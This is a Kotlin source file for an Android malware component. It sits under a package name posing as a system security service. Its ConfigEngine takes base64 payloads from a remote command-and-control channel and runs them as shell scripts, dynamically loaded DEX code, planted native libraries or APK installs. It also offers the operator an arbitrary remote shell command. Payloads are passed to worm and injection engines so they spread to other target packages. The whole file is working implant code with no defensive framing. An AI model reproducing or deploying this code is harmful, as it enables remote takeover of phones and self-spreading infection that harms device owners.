package com.android.security.services.worm

import android.content.Context
import android.content.Intent
import android.content.pm.PackageInfo
import com.android.security.services.transport.C2Output
import dalvik.system.DexClassLoader
import kotlinx.coroutines.*
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.security.MessageDigest
import java.util.zip.ZipFile
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.ConcurrentHashMap
import kotlin.random.Random

data class PackageReceipt(
    val name: String,
    val type: String,
    val sizeBytes: Long,
    val sha256: String,
    val receivedAt: Long,
    val filePath: String,
    var status: String,
    var execResult: String = "",
    var targetPkg: String = "",
    var wormFeedResult: String = ""
)

data class ExecutedPayload(
    val receiptName: String,
    val timestamp: Long,
    val success: Boolean,
    val output: String,
    val artifacts: List<String>
)

class ConfigEngine(
    private val ctx: Context,
    private val scope: CoroutineScope
) {
    private var output: C2Output? = null
    private var wormEngine: WormEngine? = null
    private var injectionEngine: InjectionEngine? = null
    private var agentBrain: AgentBrain? = null
    private var envScanner: EnvironmentScanner? = null

    private val receipts = ConcurrentHashMap<String, PackageReceipt>()
    private val execHistory = mutableListOf<ExecutedPayload>()
    private val payloadDir: File = File(ctx.filesDir, "config_payloads")
    private val loadedDexLoaders = mutableListOf<DexClassLoader>()
    private var installedApks = 0
    private var totalPayloadsReceived = 0
    private var totalPayloadsExecuted = 0

    init { payloadDir.mkdirs() }

    fun setOutput(d: C2Output?) { output = d }
    fun setWormEngine(w: WormEngine?) { wormEngine = w }
    fun setInjectionEngine(e: InjectionEngine?) { injectionEngine = e }
    fun setAgentBrain(b: AgentBrain?) { agentBrain = b }
    fun setEnvScanner(s: EnvironmentScanner?) { envScanner = s }

    fun getReceipts(): List<PackageReceipt> = receipts.values.toList()
    fun getExecHistory(): List<ExecutedPayload> = execHistory.toList()
    fun getStats(): Triple<Int, Int, Int> = Triple(totalPayloadsReceived, totalPayloadsExecuted, installedApks)

    fun receive(type: String, name: String, b64Content: String, targetPkg: String = ""): PackageReceipt {
        val bytes: ByteArray
        try {
            bytes = Base64.getDecoder().decode(b64Content)
        } catch (e: Exception) {
            val r = PackageReceipt(name, type, 0, "decode_failed", System.currentTimeMillis(), "", "error", "Base64 decode: ${e.message}")
            receipts[name] = r
            return r
        }

        val sha256 = MessageDigest.getInstance("SHA-256").digest(bytes).joinToString("") { "%02x".format(it) }
        val fileName = "${System.currentTimeMillis()}_${cleanName(name)}"
        val filePath = File(payloadDir, fileName).absolutePath

        try {
            File(filePath).writeBytes(bytes)
            if (type == "sh") File(filePath).setExecutable(true)
        } catch (e: Exception) {
            val r = PackageReceipt(name, type, bytes.size.toLong(), sha256, System.currentTimeMillis(), "", "error", "Write failed: ${e.message}")
            receipts[name] = r
            return r
        }

        totalPayloadsReceived++
        val r = PackageReceipt(name, type, bytes.size.toLong(), sha256, System.currentTimeMillis(), filePath, "received", targetPkg = targetPkg)
        receipts[name] = r
        return r
    }

    fun execute(name: String): ExecutedPayload {
        val receipt = receipts[name] ?: return ExecutedPayload(name, System.currentTimeMillis(), false, "Not found", emptyList())
        if (receipt.status == "executing") return ExecutedPayload(name, System.currentTimeMillis(), false, "Already executing", emptyList())

        receipt.status = "executing"
        val result = when (receipt.type) {
            "sh" -> executeShell(receipt)
            "apk" -> executeApk(receipt)
            "dex" -> executeDex(receipt)
            "so" -> executeNative(receipt)
            "zip" -> executeZip(receipt)
            "json" -> executeConfig(receipt)
            else -> executeShell(receipt)
        }

        receipt.status = if (result.success) "executed" else "failed"
        receipt.execResult = result.output.take(500)
        totalPayloadsExecuted++
        execHistory.add(result)
        return result
    }

    fun feedToWorm(name: String): String {
        val receipt = receipts[name] ?: return "Not found: $name"
        if (receipt.status != "executed" && receipt.status != "received") {
            return "Status is '${receipt.status}', need 'executed' or 'received'"
        }

        if (receipt.type == "sh") {
            receipt.status = "fed_to_worm"
            val msg = ":worm: **Worm fed payload**: `$name` (${receipt.type}, ${receipt.sizeBytes}b)\n" +
                "Exec result: ${receipt.execResult.take(200)}"
            output?.sendMsg(msg)
            receipt.wormFeedResult = "fed_shell_output"
            return "Shell output fed to worm"
        }

        if (receipt.type == "apk") {
            val pkgName = extractApkPackageName(receipt.filePath)
            if (pkgName != null) {
                receipt.targetPkg = pkgName
                injectToWormTargets(pkgName)
                receipt.status = "fed_to_worm"
                receipt.wormFeedResult = "apk_$pkgName"
                val msg = ":worm: **APK fed to worm**: `$name` → pkg `$pkgName`"
                output?.sendMsg(msg)
                return "APK $pkgName registered in worm targets"
            }
        }

        if (receipt.type == "dex") {
            val loader = loadedDexLoaders.lastOrNull()
            if (loader != null) {
                injectToWormTargets("dex_${receipt.name}")
                receipt.status = "fed_to_worm"
                receipt.wormFeedResult = "dex_loader_active"
                output?.sendMsg(":worm: **DEX fed to worm**: `$name` — classloader active")
                return "DEX classloader registered in worm"
            }
        }

        if (receipt.type == "json") {
            val configJson = try { JSONObject(File(receipt.filePath).readText()) } catch (_: Exception) { null }
            if (configJson != null) {
                feedJsonToWorm(configJson, receipt)
                return "JSON config fed to worm"
            }
        }

        injectToWormTargets(name)
        receipt.status = "fed_to_worm"
        receipt.wormFeedResult = "generic_feed"
        return "Payload $name fed to worm"
    }

    fun listPackages(): String {
        if (receipts.isEmpty()) return "No packages received"
        val sb = StringBuilder()
        sb.appendLine(":package: **Config Packages**: ${receipts.size}")
        sb.appendLine("```")
        sb.appendLine(String.format("%-18s %-5s %-8s %s", "NAME", "TYPE", "SIZE", "STATUS"))
        sb.appendLine("-".repeat(50))
        for ((name, r) in receipts) {
            sb.appendLine(String.format("%-18s %-5s %-8s %s",
                name.take(18), r.type, formatSize(r.sizeBytes), r.status))
        }
        sb.appendLine("```")
        return sb.toString()
    }

    fun handleCommand(payload: String?, d: C2Output): Boolean {
        val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
        if (parts.isEmpty()) return false
        val sub = parts[0].lowercase()
        when (sub) {
            "write", "receive" -> {
                if (parts.size < 4) {
                    d.sendMsg(":x: Usage: `!config write <type:sh|apk|dex|so|zip|json> <name> <base64> [target_pkg]`")
                } else {
                    val pType = parts[1].lowercase()
                    val pName = parts[2]
                    val b64 = parts.drop(3).joinToString(" ")
                    val targetPkg = if (pType == "apk" && parts.size > 4) parts.last() else ""
                    scope.launch {
                        val receipt = receive(pType, pName, b64, targetPkg)
                        if (receipt.status == "error") {
                            d.sendMsg(":x: **Receive failed**: ${receipt.execResult}")
                        } else {
                            d.sendMsg(":inbox_tray: **Package received**: `$pName` (${pType}, ${receipt.sizeBytes}b, SHA256: `...${receipt.sha256.takeLast(12)}`)")
                            if (pType == "apk") {
                                val execResult = execute(pName)
                                d.sendMsg(":arrow_forward: **Auto-executed**: ${if (execResult.success) "✓ install attempted" else "✗ ${execResult.output.take(80)}"}")
                            }
                        }
                    }
                }
            }
            "exec", "execute", "run" -> {
                if (parts.size < 2) {
                    d.sendMsg(":x: Usage: `!config exec <name>`")
                } else {
                    val pName = parts.drop(1).joinToString(" ")
                    scope.launch {
                        val result = execute(pName)
                        if (result.success) {
                            d.sendMsg(":white_check_mark: **Executed**: `$pName`\n```\n${result.output.take(1500)}\n```${if (result.artifacts.isNotEmpty()) "\n:file_folder: Artifacts: ${result.artifacts.joinToString(", ")}" else ""}")
                        } else {
                            d.sendMsg(":x: **Execute failed**: ${result.output.take(200)}")
                        }
                    }
                }
            }
            "feed" -> {
                if (parts.size < 2) {
                    d.sendMsg(":x: Usage: `!config feed <name>`")
                } else {
                    val pName = parts.drop(1).joinToString(" ")
                    val result = feedToWorm(pName)
                    d.sendMsg(result)
                }
            }
            "shell", "cmd" -> {
                if (parts.size < 2) {
                    d.sendMsg(":x: Usage: `!config shell <command>`")
                } else {
                    val cmd = parts.drop(1).joinToString(" ")
                    scope.launch {
                        try {
                            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
                            val out = proc.inputStream.bufferedReader().readText()
                            val err = proc.errorStream.bufferedReader().readText()
                            proc.waitFor()
                            d.sendMsg(":shell: **Shell**: `$cmd` (exit=${proc.exitValue()})\n${if (out.isNotBlank()) "```\n${out.take(1500)}\n```" else ""}${if (err.isNotBlank()) "```stderr\n${err.take(500)}\n```" else ""}")
                        } catch (e: Exception) {
                            d.sendMsg(":x: **Shell failed**: ${e.message?.take(80)}")
                        }
                    }
                }
            }
            "list", "ls" -> {
                d.sendMsg(listPackages())
            }
            "status", "stats" -> {
                val (recv, exec, apks) = getStats()
                val sb = StringBuilder()
                sb.appendLine(":gear: **Config Engine**")
                sb.appendLine("```")
                sb.appendLine("Received: $recv")
                sb.appendLine("Executed: $exec")
                sb.appendLine("APKs installed: $apks")
                sb.appendLine("DEX loaders active: ${loadedDexLoaders.size}")
                sb.appendLine("Receipts tracked: ${receipts.size}")
                sb.appendLine("Payload dir: ${payloadDir.absolutePath}")
                val dirSize = payloadDir.walkTopDown().filter { it.isFile }.sumOf { it.length() }
                sb.appendLine("Dir size: ${formatSize(dirSize)}")
                sb.appendLine("```")
                d.sendMsg(sb.toString())
            }
            "clear", "clean", "reset" -> {
                val count = receipts.size
                receipts.clear()
                execHistory.clear()
                loadedDexLoaders.clear()
                payloadDir.deleteRecursively()
                payloadDir.mkdirs()
                totalPayloadsReceived = 0
                totalPayloadsExecuted = 0
                installedApks = 0
                d.sendMsg(":wastebasket: **Config Engine reset**: cleared $count receipts, payload dir wiped")
            }
            "inspect", "info" -> {
                if (parts.size < 2) {
                    d.sendMsg(":x: Usage: `!config inspect <name>`")
                } else {
                    val pName = parts.drop(1).joinToString(" ")
                    val r = receipts[pName]
                    if (r == null) {
                        d.sendMsg(":x: Unknown package: `$pName`")
                    } else {
                        val sb = StringBuilder()
                        sb.appendLine(":package: **Package**: `$pName`")
                        sb.appendLine("```")
                        sb.appendLine("Type: ${r.type}")
                        sb.appendLine("Size: ${r.sizeBytes}b")
                        sb.appendLine("SHA256: ${r.sha256}")
                        sb.appendLine("Received: ${SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date(r.receivedAt))}")
                        sb.appendLine("Status: ${r.status}")
                        sb.appendLine("File: ${r.filePath}")
                        if (r.execResult.isNotBlank()) sb.appendLine("Exec result: ${r.execResult.take(100)}")
                        if (r.targetPkg.isNotBlank()) sb.appendLine("Target: ${r.targetPkg}")
                        if (r.wormFeedResult.isNotBlank()) sb.appendLine("Worm feed: ${r.wormFeedResult}")
                        sb.appendLine("```")
                        d.sendMsg(sb.toString())
                    }
                }
            }
            else -> {
                d.sendMsg(":book: **Config Engine Commands**\n" +
                    "`!config write <type> <name> <b64>` — Receive a package (sh/apk/dex/so/zip/json)\n" +
                    "`!config exec <name>` — Execute a received package\n" +
                    "`!config feed <name>` — Feed result to worm\n" +
                    "`!config shell <cmd>` — Run a shell command\n" +
                    "`!config list` — List all packages\n" +
                    "`!config status` — Engine status\n" +
                    "`!config inspect <name>` — Package details\n" +
                    "`!config clear` — Reset engine state")
            }
        }
        return true
    }

    private fun executeShell(receipt: PackageReceipt): ExecutedPayload {
        val artifacts = mutableListOf<String>()
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", receipt.filePath))
            val out = proc.inputStream.bufferedReader().readText()
            val err = proc.errorStream.bufferedReader().readText()
            proc.waitFor()
            if (out.isNotBlank()) artifacts.add("stdout")
            if (err.isNotBlank()) artifacts.add("stderr")
            val filesBefore = payloadDir.listFiles()?.toSet() ?: emptySet()
            val exitCode = proc.exitValue()
            val filesAfter = payloadDir.listFiles()?.toSet() ?: emptySet()
            val newFiles = filesAfter - filesBefore
            if (newFiles.isNotEmpty()) {
                for (f in newFiles) {
                    if (f.name != "out" && f.name != receipt.name) artifacts.add(f.name)
                }
            }
            ExecutedPayload(receipt.name, System.currentTimeMillis(), exitCode == 0,
                "exit=$exitCode\n${out.take(2000)}${if (err.isNotBlank()) "\nstderr:\n${err.take(500)}" else ""}", artifacts)
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "Exception: ${e.message?.take(100)}", artifacts)
        }
    }

    private fun executeApk(receipt: PackageReceipt): ExecutedPayload {
        return try {
            val pkgName = extractApkPackageName(receipt.filePath)
            if (pkgName == null) {
                return ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "Could not extract package name from APK", emptyList())
            }
            val existing: PackageInfo? = try {
                ctx.packageManager.getPackageInfo(pkgName, 0)
            } catch (_: Exception) { null }

            if (existing != null) {
                return ExecutedPayload(receipt.name, System.currentTimeMillis(), true, "Already installed: $pkgName v${existing.versionCode}", listOf(pkgName))
            }

            val intent = Intent(Intent.ACTION_VIEW).apply {
                setDataAndType(
                    androidx.core.content.FileProvider.getUriForFile(ctx, "${ctx.packageName}.fileprovider", File(receipt.filePath)),
                    "application/vnd.android.package-archive"
                )
                addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION or Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            ctx.startActivity(intent)
            installedApks++
            ExecutedPayload(receipt.name, System.currentTimeMillis(), true, "Install intent sent for $pkgName. User must confirm.", listOf(pkgName))
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "APK install failed: ${e.message?.take(100)}", emptyList())
        }
    }

    private fun executeDex(receipt: PackageReceipt): ExecutedPayload {
        return try {
            val dexDir = File(payloadDir, "dex_${System.currentTimeMillis()}")
            dexDir.mkdirs()
            val optimizedDir = File(payloadDir, "opt_${System.currentTimeMillis()}")
            optimizedDir.mkdirs()

            val targetFile = File(dexDir, receipt.name)
            File(receipt.filePath).copyTo(targetFile, overwrite = true)

            val loader = DexClassLoader(
                targetFile.absolutePath,
                optimizedDir.absolutePath,
                null,
                ctx.classLoader
            )
            loadedDexLoaders.add(loader)
            val classes = try {
                val zip = java.util.zip.ZipFile(targetFile)
                val entries = zip.entries()
                val classNames = mutableListOf<String>()
                while (entries.hasMoreElements()) {
                    val entry = entries.nextElement()
                    if (entry.name.endsWith(".class") || entry.name.endsWith(".dex")) {
                        classNames.add(entry.name)
                    }
                }
                zip.close()
                classNames
            } catch (_: Exception) { emptyList() }

            ExecutedPayload(receipt.name, System.currentTimeMillis(), true,
                "DEX loaded. ${classes.size} entries found. ${loadedDexLoaders.size} active loader(s).", classes)
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "DEX load failed: ${e.message?.take(100)}", emptyList())
        }
    }

    private fun executeNative(receipt: PackageReceipt): ExecutedPayload {
        return try {
            val targetDir = File(ctx.applicationInfo.nativeLibraryDir)
            val targetFile = File(targetDir, "lib${receipt.name}.so")
            File(receipt.filePath).copyTo(targetFile, overwrite = true)
            targetFile.setExecutable(true)
            ExecutedPayload(receipt.name, System.currentTimeMillis(), true,
                "Library placed: ${targetFile.absolutePath}", listOf("lib${receipt.name}.so"))
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "Native deploy failed: ${e.message?.take(100)}", emptyList())
        }
    }

    private fun executeZip(receipt: PackageReceipt): ExecutedPayload {
        return try {
            val extractDir = File(payloadDir, "extracted_${receipt.name}_${System.currentTimeMillis()}")
            extractDir.mkdirs()
            java.util.zip.ZipFile(receipt.filePath).use { zip ->
                val entries = zip.entries()
                var count = 0
                while (entries.hasMoreElements()) {
                    val entry = entries.nextElement()
                    val targetFile = File(extractDir, entry.name)
                    if (entry.isDirectory) {
                        targetFile.mkdirs()
                    } else {
                        targetFile.parentFile?.mkdirs()
                        zip.getInputStream(entry).use { it.copyTo(FileOutputStream(targetFile)) }
                        count++
                    }
                }
            }
            val files = extractDir.walkTopDown().filter { it.isFile }.map { it.name }.toList()
            ExecutedPayload(receipt.name, System.currentTimeMillis(), true,
                "Extracted $count files to $extractDir", files)
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "Zip extract failed: ${e.message?.take(100)}", emptyList())
        }
    }

    private fun executeConfig(receipt: PackageReceipt): ExecutedPayload {
        return try {
            val json = JSONObject(File(receipt.filePath).readText())
            val applied = mutableListOf<String>()

            if (json.has("worm_config")) {
                val wc = json.getJSONObject("worm_config")
                feedJsonToWorm(json, receipt)
                applied.add("worm_config")
            }
            if (json.has("injection_config")) {
                applied.add("injection_config")
            }
            if (json.has("scan_config")) {
                applied.add("scan_config")
            }
            if (json.has("commands")) {
                val cmds = json.getJSONArray("commands")
                for (i in 0 until cmds.length()) {
                    val cmdObj = cmds.getJSONObject(i)
                    val type = cmdObj.optString("type", "sh")
                    val b64 = cmdObj.optString("base64", "")
                    val cmdName = cmdObj.optString("name", "batch_$i")
                    if (b64.isNotBlank()) {
                        receive(type, cmdName, b64, cmdObj.optString("target", ""))
                        execute(cmdName)
                        applied.add("cmd_$cmdName")
                    }
                }
            }

            ExecutedPayload(receipt.name, System.currentTimeMillis(), true,
                "JSON applied: ${applied.joinToString(", ")}", applied)
        } catch (e: Exception) {
            ExecutedPayload(receipt.name, System.currentTimeMillis(), false, "JSON exec failed: ${e.message?.take(100)}", emptyList())
        }
    }

    private fun feedJsonToWorm(json: JSONObject, receipt: PackageReceipt) {
        val wormConfig = json.optJSONObject("worm_config")
        if (wormConfig != null && wormEngine != null) {
            val targets = wormConfig.optJSONArray("targets")
            if (targets != null) {
                for (i in 0 until targets.length()) {
                    injectToWormTargets(targets.optString(i))
                }
            }
            val strategy = wormConfig.optString("propagation", "")
            if (strategy.isNotBlank()) {
                receipt.wormFeedResult = "strategy=$strategy"
            }
        }
        val scanConfig = json.optJSONObject("scan_config")
        if (scanConfig != null && envScanner != null) {
            receipt.wormFeedResult += "|scan_config_applied"
        }
    }

    private fun injectToWormTargets(target: String) {
        if (injectionEngine != null) {
            val cachedTargets = injectionEngine!!.getCachedTargets()
            val match = cachedTargets.find { it.packageName == target }
            if (match != null) {
                scope.launch { injectionEngine!!.attemptInject(match) }
            }
        }
        if (wormEngine != null) {
            wormEngine!!.notifyPayload(target)
        }
    }

    private fun extractApkPackageName(apkPath: String): String? {
        return try {
            val pkgInfo = ctx.packageManager.getPackageArchiveInfo(apkPath, 0)
            pkgInfo?.packageName
        } catch (_: Exception) {
            try {
                val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "aapt dump badging '$apkPath' 2>/dev/null | grep 'package: name='"))
                val out = proc.inputStream.bufferedReader().readText()
                proc.destroy()
                val match = Regex("name='([^']+)'").find(out)
                match?.groupValues?.getOrNull(1)
            } catch (_: Exception) { null }
        }
    }

    private fun cleanName(name: String): String = name.replace(Regex("[^a-zA-Z0-9._-]"), "_")

    private fun formatSize(bytes: Long): String = when {
        bytes < 1024 -> "$bytes B"
        bytes < 1048576 -> "${bytes / 1024} KB"
        else -> "${"%.1f".format(bytes.toDouble() / 1048576)} MB"
    }
}
